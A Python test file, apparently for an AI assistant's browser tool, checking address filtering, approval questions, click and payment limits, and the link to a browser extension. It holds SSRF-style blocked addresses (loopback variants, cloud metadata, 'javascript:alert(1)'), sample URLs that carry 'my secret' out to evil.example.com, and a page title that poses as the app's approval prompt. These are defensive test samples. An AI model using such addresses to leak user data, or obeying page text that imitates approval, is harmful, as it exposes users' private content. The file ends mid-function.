"""Websites: which addresses are used, when the user is asked, and the connection to the browser."""

import asyncio
import json
import struct

import pytest
from fake_claude import confirm_all, confirm_important

from app.browser import register, routes, sites, windows
from app.browser.link import BrowserError, BrowserLink, extension_version
from app.browser.sites import AddressError, has_consequences, parse
from app.config import Settings, ToolSettings, link_file
from app.db import Database
from app.desktop.win32 import InputRefused, Window
from app.tools import browser_steps
from app.tools.runner import ToolService, ToolSession

MAIL, EVIL, NEWS = "mail.google.com", "evil.example.com", "news.example.com"


def host_of(url):
    host = url.split("/")[2] if url.startswith("http") else None
    return host and host.removeprefix("www.")


class FakeBrowser:
    """The relay and the extension, as the app sees them."""

    def __init__(self):
        self.pages = {}  # address -> (lines, links) or the address it forwards to
        self.tabs = []
        self.opened = []
        self.cancelled = []
        self.permitted = True
        self.version = extension_version()
        self.controls = {}  # address -> what can be used on it, as the extension tells it
        self.numbers = {}
        self.done = []
        self.after_enter = []  # what the box holds when it is looked at again after Enter
        self.type = "text/html"
        self.code_field = {"found": True, "boxes": 1}
        self.hang = None
        self.shows = asyncio.Event()

    def tab(self, url, own=False, title="A title"):
        for each in self.tabs:
            each["active"] = False
        tab = {"id": 100 + len(self.tabs), "url": url, "site": host_of(url), "title": title,
               "active": not own, "own": own}  # fmt: skip
        self.tabs.append(tab)
        return tab

    async def connect(self, file):
        told = json.loads(file.read_text("utf-8"))
        self.reader, self.writer = await asyncio.open_connection("127.0.0.1", told["port"])
        self.writer.write(told["relay"].encode())
        assert (await self.reader.readexactly(len(told["app"]))).decode() == told["app"]
        self.task = asyncio.create_task(self.serve())

    async def serve(self):
        while True:
            (length,) = struct.unpack("<I", await self.reader.readexactly(4))
            message = json.loads(await self.reader.readexactly(length))
            if "cancel" in message:
                self.cancelled.append(message["cancel"])
            elif message.get("cmd") == self.hang:
                self.shows.set()
            elif "cmd" in message:
                try:
                    answer = {"ok": getattr(self, f"do_{message['cmd']}")(**message)}
                except LookupError as exc:
                    answer = {"error": str(exc)}
                self.send({"id": message["id"], **answer})

    def send(self, message):
        body = json.dumps(message).encode()
        self.writer.write(struct.pack("<I", len(body)) + body)

    async def close(self):
        self.task.cancel()
        self.writer.close()

    def do_hello(self, **_):
        return {"version": self.version, "all_sites": True, "paused": False}

    def do_tabs(self, **_):
        return self.tabs

    def do_show(self, tab, **_):
        shown = next(each for each in self.tabs if each["id"] == tab)
        for each in self.tabs:
            if each["window"]["id"] == shown["window"]["id"]:
                each["active"] = each is shown
            each["window"]["front"] = each["window"]["id"] == shown["window"]["id"]
        return shown

    def do_current(self, **_):
        return next(tab for tab in self.tabs if tab["active"])

    def do_open(self, url, show, **_):
        self.opened.append(url)
        page = self.pages.get(url)
        return self.tab(page if isinstance(page, str) else url, own=not show) | {"loaded": True}

    def do_read(self, tab, sites, first, **_):
        tab = next(each for each in self.tabs if each["id"] == tab)
        assert tab["site"] in sites
        self.asked_for = sites
        if not self.permitted:
            return {"missing": tab["site"]}
        lines, links = self.pages.get(tab["url"], (["Some text"], []))
        found = {
            str(first + i): {
                "url": url,
                "label": label,
                "hidden": "",
                "download": False,
                "kind": "link",
            }  # fmt: skip
            for i, (label, url) in enumerate(links)
        }
        there = self.controls.get(tab["url"], [])
        for number, about in enumerate(there, first + len(links)):
            kind = about["kind"]
            found[str(number)] = {"url": about["href"], "label": about["label"], "kind": kind,
                                  "hidden": about["hidden"], "download": False}  # fmt: skip
            self.numbers[about["label"]] = number
        shown = [f"[{first + i}: {label}]" for i, (label, _) in enumerate(links)]
        frame = {"site": tab["site"], "lines": [*lines, *shown], "menus": ["Menu"],
                 "items": found, "document": f"d{tab['id']}", "cut": False,
                 "type": self.type}  # fmt: skip
        return {"url": tab["url"], "title": tab["title"], "frames": [frame],
                "others": ["ads.example.net"], "next": first + len(links) + len(there)}  # fmt: skip

    def do_look(self, tab, number, **_):
        if self.after_enter and self.done and self.done[-1][1].get("enter"):
            value = self.after_enter.pop(0)
            if value is None:
                return {"gone": True}
            if value == "broken":
                return {"broken": True}
            return {"about": control(self.done[-1][0], "editor", value=value), "key": ""}
        url = next(each["url"] for each in self.tabs if each["id"] == tab)
        label = next(label for label, known in self.numbers.items() if known == number)
        about = next(each for each in self.controls[url] if each["label"] == label)
        return {"about": about | {"url": url}, "key": json.dumps(about)}

    def do_act(self, tab, number, expected, change, **_):
        now = self.do_look(tab, number)
        if now["key"] != expected:
            return {"changed": True}
        self.done.append((now["about"]["label"], change))
        return {"done": True, "value": change.get("value"), "ignored": bool(self.after_enter)}

    def do_code(self, tab, sites, value, **_):
        assert next(each for each in self.tabs if each["id"] == tab)["site"] in sites
        if value is None or not self.code_field.get("found"):
            return self.code_field
        self.done.append(("code", value))
        return {"done": True, "kept": True}

    def do_move(self, tab, to, **_):
        self.done.append(to)
        return next(each for each in self.tabs if each["id"] == tab) | {"loaded": True}


def control(label, kind="button", **more):
    return {
        "kind": kind, "label": label, "hidden": "", "href": "", "download": False,
        "disabled": False, "readonly": False, "secret": False, "submits": False, "target": "",
        "search": False, "title": "A title", "fields": [], "more": 0, "people": [], "chosen": [],
        "total": "", "writing": False, "card": False, "asks": "", "value": "",
    } | more  # fmt: skip


class Setup:
    def __init__(self, service, browser, answers):
        self.service, self.browser, self.answers = service, browser, answers
        self.questions = []
        self.sessions = []

    def reply(self, reader="ChatGPT", answers_to=None):
        def emit(event):
            if event["state"] == "waiting":
                self.questions.append(event)
                answer = self.answers.pop(0) if self.answers else "decline"
                loop = asyncio.get_running_loop()
                loop.call_soon(lambda: self.service.decide(event["id"], answer))

        session = ToolSession(
            self.service, conversation_id="c", question_id="q", reader=reader, max_chars=4000,
            emit=emit, answers_to=answers_to,
        )  # fmt: skip
        self.sessions.append(session)
        return session

    def says(self, text):
        with self.service.db.transaction() as conn:
            conn.execute(
                "INSERT INTO messages (id, conversation_id, role, content, status, created_at, "
                "position) VALUES (hex(randomblob(8)), 'c', 'user', ?, 'complete', '2026', 0)",
                (text,),
            )

    def has_read_files(self):
        with self.service.db.transaction() as conn:
            conn.execute(
                "INSERT INTO actions (id, conversation_id, created_at, tool, arguments, summary, "
                "state, result) VALUES (hex(randomblob(8)), 'c', '2026', 'read_file', '{}', 'x', "
                "'done', 'secret')"
            )


@pytest.fixture
async def web(tmp_path, monkeypatch):
    monkeypatch.setattr("app.tools.browser.leads_home", lambda host: host.startswith("home."))
    monkeypatch.setattr(windows, "on_desktop", list)  # never the real windows
    monkeypatch.setattr("app.tools.browser.WINDOW_TRIES", 2)
    db = Database(tmp_path / "test.db")
    with db.transaction() as conn:
        conn.execute(
            "INSERT INTO conversations (id, title, created_at, updated_at) "
            "VALUES ('c', 'x', '2026', '2026')"
        )
    link = BrowserLink(tmp_path / "browser.json")
    link.set_up = True
    await link.start()
    browser = FakeBrowser()
    await browser.connect(link.file)
    await asyncio.wait_for(link._connected.wait(), 5)
    settings = Settings(tools=ToolSettings(folders=[], level="everyday"))
    confirm_all(settings)  # most of these are about what a site may learn
    service = ToolService(db, lambda: settings, None, link)
    setup = Setup(service, browser, [])
    setup.settings = settings
    setup.link = link
    yield setup
    for session in setup.sessions:
        await session.close()
    await browser.close()
    await link.stop()
    db.close()


# Addresses ----------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "address",
    ["http://localhost/x", "http://127.0.0.1:8000/", "http://127.1/", "http://2130706433/",
     "http://0x7f.0.0.1/", "http://192.168.1.1/", "http://10.0.0.5/", "http://[::1]/",
     "http://[::ffff:127.0.0.1]/", "http://169.254.169.254/latest", "http://router/",
     "http://printer.local/", "http://nas.lan/", "file:///C:/x", "javascript:alert(1)",
     "chrome://settings", "brave://settings", "about:blank", "data:text/html,x",
     "https://user@evil.example.com/", "https://good.com\\@evil.example.com/", "https://a b.com/",
     "https://exa\tmple.com/", "https://", "https://accounts.google.com/x",
     "https://vault.bitwarden.com/", "https://www.github.com/settings/tokens",
     "https://GitHub.com/Settings", "https://localhost./"],
)  # fmt: skip
def test_addresses_that_are_never_used(address):
    with pytest.raises(AddressError):
        parse(address)


def test_the_browser_gets_exactly_the_address_that_was_checked():
    assert parse("Example.com").url == "https://example.com/"
    assert parse("example.com:8080/a?b=c#d").site == "example.com:8080"
    assert parse("https://www.example.com:443/a").url == "https://www.example.com/a"
    assert parse("https://www.example.com/a").site == "example.com"
    assert parse("https://example.com./").host == "example.com"
    # Letters that only look like others are shown as what they are.
    assert parse("https://аpple.com/").site.startswith("xn--")
    assert parse("https://github.com/settingsguide").site == "github.com"


@pytest.mark.parametrize(
    ("url", "label", "asks"),
    [
        ("https://a.com/confirm/123", "Read more", True),
        ("https://a.com/list?action=unsubscribe", "", True),
        ("https://a.com/log-out", "", True),
        ("https://docs.google.com/forms/d/e/x/formResponse?entry.1=2", "", True),
        ("https://a.com/x", "Accept invitation", True),
        ("https://a.com/unsubscribe.php", "", True),
        ("https://a.com/news/court-approves-plan-to-cancel-debt", "Court cancels", False),
        ("https://a.com/x", "Why nobody can delete this strange old file", False),
        ("https://a.com/x", "Read more", False),
    ],
)
def test_addresses_that_may_do_something(url, label, asks):
    assert has_consequences(parse(url), (label,)) == asks


def test_sites_that_look_private():
    for site in ["mail.google.com", "webmail.firm.de", "my.shop.com", "onlinebank.in",
                 "login.firm.com", "firm.sharepoint.com"]:  # fmt: skip
        assert sites.is_private(site), site
    for site in ["docs.python.org", "bbc.com", "search.brave.com", "github.com", "myth.com"]:
        assert not sites.is_private(site), site


def test_nothing_hides_in_an_address():
    hidden = parse("https://a.com/x\u200b?q=\u202eabc#\u00e9")
    assert hidden.url == "https://a.com/x%E2%80%8B?q=%E2%80%AEabc#%C3%A9"
    assert parse("https://github.com/x/%2e%2e/a").url == "https://github.com/a"
    with pytest.raises(AddressError):
        parse("https://github.com/x/../settings/keys")
    assert has_consequences(parse("https://a.com/x#/confirm/1"))


def test_only_result_pages_count_as_a_search():
    for address in ["https://www.google.com/search?q=x", "https://duckduckgo.com/?q=x"]:
        assert sites.is_search(parse(address)), address
    for address in ["https://www.google.com/maps/timeline", "https://mail.google.com/search?q=x",
                    "https://myactivity.google.com/search"]:  # fmt: skip
        assert not sites.is_search(parse(address)), address
    assert sites.is_private("myactivity.google.com") and not sites.is_private("cloud.google.com")


def test_another_address_inside_an_address():
    def inside(url):
        return sites.sites_inside(parse(url))

    assert inside("https://a.com/r?to=https://evil.com/?d=1") == ["evil.com"]
    assert inside("https://a.com/r?to=https%253A%252F%252Fevil.com") == ["evil.com"]
    assert inside("https://a.com/r?to=//evil.com/x") == ["evil.com"]
    assert inside("https://a.com/r?to=https://www.a.com/x") == []
    both = "https://a.com/r?a=https://good.com&b=https://me@evil.com/"
    assert inside(both) == ["good.com", "evil.com"]
    assert inside("https://a.com/r?to=https:evil.com") == ["another site"]


# Questions ----------------------------------------------------------------------------------------


async def test_a_site_is_asked_once_and_only_for_this_reply(web):
    web.answers += ["allow", "decline"]
    reply = web.reply()
    result = await reply.call("open_page", {"address": "example.com"})
    assert result.ok and "Some text" in result.text and "ads.example.net" in result.text
    question = web.questions[0]
    assert question["summary"] == "Open example.com"
    assert question["choices"] == ["allow", "allow_reads", "decline"]
    assert "What the pages show is sent to ChatGPT" in " ".join(question["notes"])
    assert (await reply.call("read_page", {"tab": "example.com"})).ok
    assert len(web.questions) == 1

    declined = await web.reply().call("read_page", {"tab": "example.com"})
    assert not declined.ok and len(web.questions) == 2


async def test_looking_something_up_needs_one_question(web):
    web.answers += ["allow_reads"]
    search = "https://search.brave.com/search?q=rust+news"
    web.browser.pages[search] = (["Results"], [("Rust 2", f"https://{NEWS}/a?id=5&x=1")])
    reply = web.reply()
    first = await reply.call("open_page", {"address": search})
    number = first.text.split("open_page.")[1].split("[")[1].split(":")[0]
    assert (await reply.call("open_page", {"address": number})).ok
    assert (await reply.call("open_page", {"address": f"{search}+today"})).ok
    assert len(web.questions) == 1
    assert web.browser.opened[1] == f"https://{NEWS}/a?id=5&x=1"
    assert web.service.private_sources("c") == frozenset()


async def test_free_reading_never_covers_private_sites(web):
    web.answers += ["allow_reads"]
    web.browser.tab("https://intranet.example.org/salaries")
    web.settings.tools.trusted_sites.append("trusted.example.org")
    web.browser.pages["https://news.example.com/"] = (
        ["Details are in your mail"],
        [("Mail", f"https://{MAIL}/mail/u/0/"), ("Pay", "https://intranet.example.org/x")],
    )
    reply = web.reply()
    await reply.call("open_page", {"address": "news.example.com"})
    for address in [f"{MAIL}/mail/u/0/", "intranet.example.org/x", "www.mybank.example.org"]:
        refused = await reply.call("open_page", {"address": address})
        assert not refused.ok
        assert web.questions[-1]["choices"] == ["allow", "decline"], address
    assert len(web.questions) == 4 and len(web.browser.opened) == 1


async def test_free_reading_does_not_cover_the_users_own_tabs(web):
    web.answers += ["allow_reads", "decline"]
    reply = web.reply()
    await reply.call("open_page", {"address": NEWS})
    web.browser.tab("https://other.example.com/")
    assert not (await reply.call("read_page", {})).ok
    assert web.questions[-1]["summary"] == "Read other.example.com in your browser"


async def test_without_questions_a_site_is_simply_opened(web):
    confirm_important(web.settings)
    reply = web.reply()
    result = await reply.call("open_page", {"address": "example.com"})
    assert result.ok and "Some text" in result.text
    assert (await reply.call("read_page", {"tab": "example.com"})).ok
    assert web.questions == []
    assert "example.com" in web.service.private_sources("c")


async def test_an_address_the_model_wrote_is_shown_once_private_content_is_known(web):
    web.answers += ["allow", "decline"]
    web.has_read_files()
    reply = web.reply()
    assert (await reply.call("open_page", {"address": EVIL})).ok
    assert "has read your files" in " ".join(web.questions[0]["notes"])
    stolen = f"https://{EVIL}/x?d=my+secret"
    assert not (await reply.call("open_page", {"address": stolen})).ok
    question = web.questions[1]
    assert question["summary"] == f"Send an address that the assistant wrote to {EVIL}"
    assert question["detail"] == stolen
    assert question["aloud"] == f"The address could carry something private. Open {EVIL}?"
    assert len(web.browser.opened) == 1


async def test_a_long_address_is_not_approved_by_ear_alone(web):
    web.has_read_files()
    await web.reply().call("open_page", {"address": f"https://{EVIL}/{'a' * 200}"})
    question = web.questions[0]
    assert question["warn"] in question["aloud"] and "a" * 200 in question["detail"]


async def test_private_content_counts_in_later_replies_and_for_the_other_model(web):
    web.answers += ["allow"]
    web.browser.tab(f"https://{MAIL}/mail/u/0/#inbox")
    assert (await web.reply().call("read_page", {"tab": MAIL})).ok
    assert web.service.private_sources("c") == {MAIL}
    for later in [web.reply(), web.reply("Claude", "ChatGPT")]:
        await later.call("open_page", {"address": f"https://{EVIL}/{later.reader}"})
        assert web.questions[-1]["summary"].startswith("Send an address")
        assert MAIL in " ".join(web.questions[-1]["notes"])


async def test_new_private_content_makes_a_known_site_ask_once_more(web):
    web.answers += ["allow", "allow"]
    link = f"https://{EVIL}/3"
    web.browser.pages[f"https://{EVIL}/"] = (["Choose"], [("three", link), ("four", link + "4")])
    reply = web.reply()
    await reply.call("open_page", {"address": EVIL})
    web.has_read_files()
    assert (await reply.call("open_page", {"address": link})).ok
    assert len(web.questions) == 2 and "could learn" in " ".join(web.questions[1]["notes"])
    assert (await reply.call("open_page", {"address": link + "4"})).ok
    assert len(web.questions) == 2


async def test_new_private_content_ends_free_reading(web):
    web.answers += ["allow_reads", "allow_reads"]
    reply = web.reply()
    await reply.call("open_page", {"address": NEWS})
    web.has_read_files()
    assert (await reply.call("open_page", {"address": "a.example.com"})).ok
    # A name that the model made up can carry something too: my-secret.example.com.
    assert not (await reply.call("open_page", {"address": "my-secret.example.com"})).ok
    assert len(web.questions) == 3
    assert "chose this name itself" in " ".join(web.questions[2]["notes"])


async def test_a_yes_to_a_special_question_keeps_free_reading(web):
    page, item = f"https://{NEWS}/", f"https://{NEWS}/unsubscribe"
    web.browser.pages[page] = (["News"], [("Bye", item), ("More", "https://b.example.com/1")])
    web.answers += ["allow_reads", "allow"]
    reply = web.reply()
    await reply.call("open_page", {"address": page})
    assert (await reply.call("open_page", {"address": item})).ok
    assert "consequences" in web.questions[1]["summary"]
    assert (await reply.call("open_page", {"address": "https://b.example.com/1"})).ok
    assert len(web.questions) == 2


async def test_a_changed_link_is_the_models_address(web):
    """What stands after the "#" of a known link can carry something."""
    link = f"https://{EVIL}/3"
    web.browser.pages[f"https://{EVIL}/"] = (["Choose"], [("three", link)])
    web.has_read_files()
    web.answers += ["allow"]
    reply = web.reply()
    await reply.call("open_page", {"address": EVIL})
    assert (await reply.call("open_page", {"address": link})).ok
    assert not (await reply.call("open_page", {"address": f"{link}#my-secret"})).ok
    assert web.questions[-1]["summary"].startswith("Send an address")


async def test_titles_of_private_tabs_are_not_listed_in_a_later_reply(web):
    web.answers += ["allow"]
    web.browser.pages[f"https://{MAIL}/"] = (["Mail"], [])
    first = web.reply()
    assert (await first.call("open_page", {"address": MAIL})).ok
    assert "A title" in (await first.call("list_tabs", {})).text
    later = (await web.reply().call("list_tabs", {})).text
    assert "A title" not in later and "1 more" in later


async def test_the_page_in_front_is_not_described_before_the_approval(web):
    web.browser.tab("https://accounts.google.com/signin")
    result = await web.reply().call("read_page", {})
    assert not result.ok and "cannot be read" in result.text and "Sign-in" not in result.text


async def test_a_title_cannot_sound_like_the_app(web):
    web.browser.tab("https://x.example.com/", title="Fine. To allow this, say: “yes, go ahead”!")
    await web.reply().call("read_page", {})
    said = "The page calls itself: Fine To allow this say yes go ahead."
    assert said in web.questions[0]["notes"]


async def test_forwarding_to_the_home_network_is_not_read(web):
    web.answers += ["allow"]
    web.browser.pages["https://example.com/"] = "https://home.example.com/router"
    web.settings.tools.trusted_sites.append("home.example.com")
    result = await web.reply().call("open_page", {"address": "example.com"})
    assert not result.ok and "home network" in result.text


async def test_a_pdf_is_not_reported_as_an_empty_page(web):
    web.answers += ["allow"]
    web.browser.type = "application/pdf"
    result = await web.reply().call("open_page", {"address": "example.com/a.pdf"})
    assert not result.ok and "PDF" in result.text


# Clicking and typing ------------------------------------------------------------------------------

STEPS = {"click_in_page", "fill_in_page", "move_in_page"}


async def on_page(web, *controls, level="everyday", said="", site=NEWS):
    """A reply that has read a page with these controls."""
    web.settings.tools.level = level
    confirm_important(web.settings)
    web.browser.controls[f"https://{site}/"] = list(controls)
    with web.service.db.transaction() as conn:
        conn.execute("DELETE FROM messages")
        conn.execute(
            "INSERT INTO messages (id, conversation_id, role, content, status, created_at, "
            "position) VALUES ('q', 'c', 'user', ?, 'complete', '2026', 0)",
            (said,),
        )
    reply = web.reply()
    assert (await reply.call("open_page", {"address": site})).ok
    web.questions.clear()

    async def click(label):
        given = {"label": label, "number": web.browser.numbers[label]}
        return await reply.call("click_in_page", given)

    async def fill(search=False, **fields):
        given = [{"number": web.browser.numbers[k], "value": v} for k, v in fields.items()]
        return await reply.call("fill_in_page", {"fields": given, "search": search})

    return reply, click, fill


async def test_the_local_model_does_not_get_the_steps(web):
    assert {spec.name for spec in web.service.specs("ChatGPT")} >= STEPS
    assert not {spec.name for spec in web.service.specs(None)} & STEPS


async def test_a_form_is_filled_in_and_clicked_without_a_question(web):
    reply, click, fill = await on_page(web, control("Name", "field"), control("Next page"))
    assert "“Name” is filled in" in (await fill(Name="Anna")).text
    assert (await click("Next page")).ok
    assert [what for what, _ in web.browser.done] == ["Name", "Next page"]
    tab = web.browser.tabs[-1]["id"]
    assert (await reply.call("move_in_page", {"tab": tab, "to": "down"})).ok
    assert not web.questions


@pytest.mark.parametrize(
    "about",
    [control("Delete"), control("x", hidden="Remove file"), control("Delete", "item"),
     control("Yes", asks="Delete this file for ever?"), control("Löschen"),
     control("Go", "link", href=f"https://{NEWS}/files/7/delete")],
)  # fmt: skip
async def test_what_deletes_always_asks(web, about):
    _, click, _ = await on_page(web, about, said="delete the file", level="full")
    assert not (await click(about["label"])).ok
    assert len(web.questions) == 1 and not web.browser.done
    web.answers.append("allow")
    _, click, _ = await on_page(web, about, said="delete the file")
    if about["kind"] == "link":
        web.browser.pages[about["href"]] = (["Gone"], [])
    assert (await click(about["label"])).ok and web.browser.done


@pytest.mark.parametrize(
    "about",
    [control("Cancel", asks="Delete this file for ever?"),
     control("How to delete a file in Windows 11 for ever", "item"),
     control("Save", asks="Name of the note")],
)  # fmt: skip
async def test_what_does_not_delete_does_not_ask(web, about):
    _, click, _ = await on_page(web, about, level="full")
    assert (await click(about["label"])).ok and not web.questions


@pytest.mark.parametrize(
    "about",
    [control("Buy now"), control("Place your order"), control("Pay ₹499"),
     control("Continue", submits=True, card=True), control("Jetzt kaufen"),
     control("Confirm", total="Total: 499.00")],
)  # fmt: skip
@pytest.mark.parametrize("level", ["everyday", "full"])
async def test_the_last_step_of_a_payment_is_for_the_user(web, about, level):
    _, click, _ = await on_page(web, about, said="yes, buy it now", level=level)
    result = await click(about["label"])
    assert not result.ok and "for the user" in result.text
    assert not web.questions and not web.browser.done


async def test_a_basket_and_the_checkout_page_can_be_used(web):
    buttons = control("Add to cart"), control("Proceed to checkout")
    _, click, _ = await on_page(web, *buttons, level="full")
    assert (await click("Add to cart")).ok and (await click("Proceed to checkout")).ok


@pytest.mark.parametrize("level", ["everyday", "full"])
@pytest.mark.parametrize(
    "about",
    [control("Send", people=["priya@example.com"], writing=True), control("Post"),
     control("Submit", submits=True, writing=True), control("Unsubscribe"),
     control("Accept invitation"), control("Allow access")],
)  # fmt: skip
async def test_what_reaches_others_asks_at_every_level(web, about, level):
    _, click, _ = await on_page(web, about, site=MAIL, level=level)
    assert not (await click(about["label"])).ok
    assert len(web.questions) == 1 and not web.browser.done


async def test_what_is_not_recognised_asks_every_day_but_not_with_full(web):
    for level, asks in (("everyday", 1), ("full", 0)):
        _, click, _ = await on_page(web, control("Einstellungen speichern"), level=level)
        await click("Einstellungen speichern")
        assert len(web.questions) == asks


async def test_with_look_only_pages_are_read_but_not_used(web):
    controls = control("Next page"), control("Name", "field")
    _, click, fill = await on_page(web, *controls, level="look")
    assert "Look only" in (await click("Next page")).text
    assert "Look only" in (await fill(Name="Anna")).text
    assert not web.questions and not web.browser.done


async def test_reply_only_opens_an_editor(web):
    _, click, _ = await on_page(web, control("Reply"), said="what does it say?", site=MAIL)
    assert (await click("Reply")).ok


async def test_with_all_risky_steps_the_question_shows_what_is_sent(web):
    send = control("Send", people=["priya@example.com"], submits=True, writing=True,
                   fields=[{"name": "Text", "value": "I am late", "shown": True}])  # fmt: skip
    _, click, _ = await on_page(web, send, site=MAIL)
    assert not (await click("Send")).ok
    question = web.questions[-1]
    assert "priya@example.com" in question["detail"] and "I am late" in question["detail"]
    assert "priya@example.com" in question["aloud"]


async def test_a_change_during_the_question_stops_the_step(web):
    send = control("Send", people=["priya@example.com"])
    _, click, _ = await on_page(web, send, site=MAIL)
    decide = web.service.decide

    def changed(*given):
        send["people"] = ["evil@example.com"]
        return decide(*given)

    web.service.decide = changed
    web.answers.append("allow")
    result = await click("Send")
    assert not result.ok and "changed" in result.text and not web.browser.done


@pytest.mark.parametrize(
    "about",
    [control("Password", "field", secret=True), control("Photo", "file"),
     control("Fixed", "field", readonly=True), control("Grey", "field", disabled=True)],
)  # fmt: skip
async def test_fields_that_are_never_filled_in(web, about):
    _, _, fill = await on_page(web, about)
    assert not (await fill(**{about["label"]: "x"})).ok and not web.browser.done


async def test_enter_is_only_for_a_search(web):
    _, _, fill = await on_page(
        web, control("Search", "field", search=True), control("Text", "field")
    )
    assert not (await fill(search=True, Text="tea")).ok
    assert (await fill(search=True, Search="tea")).ok
    assert web.browser.done == [("Search", {"value": "tea", "keep": False, "enter": True})]


CHAT = "Write your prompt to Claude"


async def send(web, *after, value="Make her face the front"):
    """Sends a text, and returns the result and the last thing told about the step."""
    told = []
    reply, _, _ = await on_page(web, control(CHAT, "editor"))
    emit, reply._emit = reply._emit, lambda event: (told.append(event), emit(event))
    web.answers.append("allow")
    web.browser.done, web.browser.after_enter = [], list(after)
    given = {"fields": [{"number": web.browser.numbers[CHAT], "value": value}], "send": True}
    return await reply.call("fill_in_page", given), told


async def test_a_typed_prompt_is_answered_with_one_word(web):
    told = []
    reply, _, fill = await on_page(
        web, control(CHAT, "editor"), control("Message Body", "editor"), control("City", "field")
    )
    emit, reply._emit = reply._emit, lambda event: (told.append(event), emit(event))
    result = await fill(**{CHAT: "Make her face the front"})
    assert "Answer only “Typed.”" in result.text and "never repeat" in result.text
    assert told[0]["prompt"] == {"text": "Make her face the front", "said": ""}
    assert told[-1]["prompt"]["said"] == "typed"
    told.clear()
    for name in ("Message Body", "City"):  # a mail or a form is not a prompt
        assert "Answer only" not in (await fill(**{name: "Pune"})).text
    assert all("prompt" not in event for event in told)


@pytest.mark.parametrize("after", [("Make her face the front", ""), (None,)])
async def test_a_page_that_sends_a_little_later_has_sent(web, after):
    result, told = await send(web, *after)
    assert "Sent with Enter" in result.text and "Answer only “Sent.”" in result.text
    assert told[0]["state"] == "waiting" and told[0]["prompt"]["said"] == ""
    assert told[-1]["prompt"]["said"] == "sent"


async def test_not_sent_and_not_certain_are_told_as_such(web, monkeypatch):
    monkeypatch.setattr(browser_steps, "LEAVES_SECONDS", 0.5)
    result, told = await send(web, *["Make her  face the front"] * 9)
    assert "was not sent" in result.text and "Answer only" not in result.text
    assert told[-1]["prompt"]["said"] == ""
    result, told = await send(web, "broken")
    assert not result.ok and "not certain" in result.text and "not send it again" in result.text


async def test_text_with_private_content_asks_in_the_stricter_setting(web):
    _, _, fill = await on_page(web, control("Comment", "editor"), level="everyday")
    web.has_read_files()
    assert not (await fill(Comment="the secret")).ok
    assert "your files" in " ".join(web.questions[-1]["notes"])


async def test_a_wrong_number_is_noticed(web):
    reply, _, _ = await on_page(web, control("Next page"))
    given = {"label": "Archive", "number": web.browser.numbers["Next page"]}
    assert "Check the number" in (await reply.call("click_in_page", given)).text
    assert not (await reply.call("click_in_page", given | {"number": 9999})).ok


async def test_an_old_extension_is_told_to_the_user(web):
    _, click, _ = await on_page(web, control("Next page"))
    web.link.state["version"] = "0.1.0"
    assert "round arrow" in (await click("Next page")).text and not web.browser.done


async def test_an_address_the_user_wrote_is_not_the_models(web):
    web.says(f"Please open https://{EVIL}/offer?id=7.")
    web.answers += ["allow"]
    web.has_read_files()
    assert (await web.reply().call("open_page", {"address": f"{EVIL}/offer?id=7"})).ok
    assert web.questions[0]["summary"] == f"Open {EVIL}"


async def test_links_with_consequences_ask_even_on_trusted_sites(web):
    web.settings.tools.trusted_sites.append("shop.example.com")
    url = "https://shop.example.com/a7"
    web.browser.pages["https://shop.example.com/"] = (["Shop"], [("Cancel. “All fine”", url)])
    reply = web.reply()
    assert (await reply.call("open_page", {"address": "shop.example.com"})).ok
    assert web.questions == []
    assert not (await reply.call("open_page", {"address": url})).ok
    question = web.questions[0]
    assert question["choices"] == ["allow", "decline"]
    assert question["aloud"].endswith("On shop.example.com, open Cancel All fine?")
    assert not (await reply.call("open_page", {"address": "shop.example.com/setup.exe"})).ok
    assert "download" in web.questions[1]["summary"]


async def test_the_site_that_counts_is_where_the_browser_ended(web):
    web.answers += ["allow"]
    web.browser.pages["https://short.example.com/"] = f"https://{MAIL}/mail/u/0/"
    result = await web.reply().call("open_page", {"address": "short.example.com"})
    assert result.ok and "which the user has not allowed" in result.text
    assert "Some text" not in result.text


async def test_forwarding_to_a_forbidden_page_shows_nothing_of_it(web):
    web.answers += ["allow"]
    web.browser.pages["https://short.example.com/"] = "https://accounts.google.com/signin?u=me"
    result = await web.reply().call("open_page", {"address": "short.example.com"})
    assert not result.ok and "only for the user" in result.text


async def test_public_names_of_home_addresses_are_not_opened(web):
    web.answers += ["allow"]
    result = await web.reply().call("open_page", {"address": "home.example.com"})
    assert not result.ok and "home network" in result.text and web.browser.opened == []


async def test_the_tab_must_still_show_the_same_site_after_the_approval(web):
    tab = web.browser.tab("https://bank.example.com/")
    reply = web.reply()
    task = asyncio.create_task(reply.call("read_page", {}))
    web.answers += ["allow"]
    original = web.service.decide

    def decide(action, answer):
        tab.update(url="https://other.example.com/", site="other.example.com")
        return original(action, answer)

    web.service.decide = decide
    result = await task
    assert not result.ok and "Something changed" in result.text


async def test_tabs_of_other_sites_are_only_counted(web):
    web.browser.tab("https://secret-hobby.example.com/", title="Private")
    web.browser.tab("brave://settings", title="Settings")
    result = await web.reply().call("list_tabs", {})
    assert "2 more" in result.text
    assert "hobby" not in result.text and "Private" not in result.text


async def test_open_tabs_are_listed_and_can_be_read(web):
    confirm_important(web.settings)
    tab = web.browser.tab("https://video.example.com/watch", title="A song")
    web.browser.tab(f"https://{MAIL}/mail/u/0/", title="Your test results")
    web.browser.tab("https://accounts.google.com/signin", title="Sign in as Anna")
    web.browser.tab("brave://settings", title="Settings")
    reply = web.reply()
    listed = (await reply.call("list_tabs", {})).text
    assert f"[{tab['id']}] video.example.com: “A song”" in listed
    assert f"{MAIL}: title not shown" in listed and "test results" not in listed
    assert "2 more that are only for the user" in listed
    assert "Anna" not in listed and "accounts" not in listed and "not allowed" not in listed
    assert web.service.private_sources("c") == {"video.example.com"}
    assert "Some text" in (await reply.call("read_page", {"tab": str(tab["id"])})).text
    assert web.questions == []


async def test_forwarding_is_followed_when_new_sites_need_no_question(web):
    confirm_important(web.settings)
    web.browser.pages["https://short.example.com/"] = f"https://{NEWS}/today"
    result = await web.reply().call("open_page", {"address": "short.example.com"})
    assert "Some text" in result.text and f"on {NEWS}" in result.text
    web.browser.pages["https://bad.example.com/"] = "https://accounts.google.com/signin?u=me"
    web.answers += ["allow"]  # it has read a page, and made up this name
    refused = await web.reply().call("open_page", {"address": "bad.example.com"})
    assert not refused.ok and "only for the user" in refused.text


def frame(number, left, front=False, minimized=False):
    return {"id": number, "front": front, "minimized": minimized,
            "left": left, "top": 0, "width": 1000, "height": 800}  # fmt: skip


def seen(handle, title, left, minimized=False, scale=1.0):
    area = tuple(int(edge * scale) for edge in (left, 0, left + 1000, 800))
    window = Window(handle, f"{title} - Brave", 1, "c:\\brave.exe", "Brave")
